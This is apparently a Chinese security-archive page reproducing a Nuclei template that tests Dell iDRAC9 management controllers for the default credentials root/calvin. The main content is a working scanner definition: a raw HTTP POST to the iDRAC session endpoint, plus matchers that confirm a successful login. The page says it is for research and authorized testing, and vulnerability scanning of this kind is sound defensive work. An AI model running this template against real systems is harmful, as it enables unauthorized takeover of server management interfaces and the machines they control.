---
title: 'dell-idrac9-default-login: DELL iDRAC9 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: dell idrac9
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dell/dell-idrac9-default-login.yaml
biupoc_url: https://poc.biu.life/ti/O4SwJwhp-_pNR5u5V7CIPC007XOjWZ5zXQjAM4KrFyqYyGkg6gwGZKg4ch8MEJTmYod2dC3KYDftBZy9yeEebMQErIo6Q7Q
references:
- https://www.dell.com/support/kbdoc/en-us/000133536/dell-poweredge-what-is-the-default-username-and-password-for-idrac
- https://www.dell.com/support/contents/en-in/videos/videoplayer/how-to-log-in-to-idrac9-with-the-default-password/6336297377112
- https://community.spiceworks.com/t/log-in-to-idrac9-with-the-default-password/945817
- https://www.dell.com/support/manuals/en-aw/idrac9-lifecycle-controller-v3.0-series/idrac_3.00.00.00_ug/secure-default-password?guid=guid-a60a7699-584f-4245-b7e7-9a447dd4229f&lang=en-us
- https://www.dell.com/community/en/conversations/systems-management-general/idrac-9-user-name-with-secure-password/647f9f5af4ccf8a8de424fa7
- https://www.reddit.com/r/homelab/comments/1gi8ywu/idrac9_username_and_password_are_not_working/
- https://www.youtube.com/watch?v=Z1MUWvoyTbo
- https://medium.com/@webhostingprime.com/default-idrac-password-dell-idrac-default-login-details-f9478d248bc2
- https://www.dell.com/support/kbdoc/en-us/000177787/how-to-change-the-default-login-password-of-the-idrac-9
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/dell/dell-idrac9-default-login.yaml
- https://s4e.io/tools/dell-idrac9-default-login-scanner
---

# dell-idrac9-default-login: DELL iDRAC9 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/O4SwJwhp-_pNR5u5V7CIPC007XOjWZ5zXQjAM4KrFyqYyGkg6gwGZKg4ch8MEJTmYod2dC3KYDftBZy9yeEebMQErIo6Q7Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dell idrac9
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DELL iDRAC9 default login credentials was discovered.

## PoC

```yaml
id: dell-idrac9-default-login

info:
  name: DELL iDRAC9 - Default Login
  author: kophjager007,milo2012
  severity: high
  description: |
    DELL iDRAC9 default login credentials was discovered.
  reference:
    - https://www.dell.com/support/kbdoc/en-us/000177787/how-to-change-the-default-login-password-of-the-idrac-9
  classification:
    cwe-id: cwe-798
  metadata:
    max-request: 1
  tags: dell,idrac,default-login,vuln

http:
  - raw:
      - |
        POST /sysmgmt/2015/bmc/session HTTP/1.1
        Host: {{Hostname}}
        User: "{{username}}"
        Password: "{{password}}"

    payloads:
      username:
        - root
      password:
        - calvin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: regex
        name: authresult
        regex:
          - '"authResult"\s*:\s*0'

      - type: status
        status:
          - 201
          - 200
# digest: 490a0046304402205c471e3c04992a1712056e0a74d45f8fc75b4b27b01ae2d399b884bce966778f022008749d741ec6b660f9744f6e94d907e6f71f6286eec6cde6ac32be6ef0c0ad11:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dell-idrac9-default-login-dell-idrac9-default-login.yaml`](../../pocs/2025/2025_dell-idrac9-default-login-dell-idrac9-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dell/dell-idrac9-default-login.yaml
- https://www.dell.com/support/kbdoc/en-us/000133536/dell-poweredge-what-is-the-default-username-and-password-for-idrac
- https://www.dell.com/support/contents/en-in/videos/videoplayer/how-to-log-in-to-idrac9-with-the-default-password/6336297377112
- https://community.spiceworks.com/t/log-in-to-idrac9-with-the-default-password/945817
- https://www.dell.com/support/manuals/en-aw/idrac9-lifecycle-controller-v3.0-series/idrac_3.00.00.00_ug/secure-default-password?guid=guid-a60a7699-584f-4245-b7e7-9a447dd4229f&lang=en-us
- https://www.dell.com/community/en/conversations/systems-management-general/idrac-9-user-name-with-secure-password/647f9f5af4ccf8a8de424fa7
- https://www.reddit.com/r/homelab/comments/1gi8ywu/idrac9_username_and_password_are_not_working/
- https://www.youtube.com/watch?v=Z1MUWvoyTbo
- https://medium.com/@webhostingprime.com/default-idrac-password-dell-idrac-default-login-details-f9478d248bc2
- https://www.dell.com/support/kbdoc/en-us/000177787/how-to-change-the-default-login-password-of-the-idrac-9
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/dell/dell-idrac9-default-login.yaml
- https://s4e.io/tools/dell-idrac9-default-login-scanner
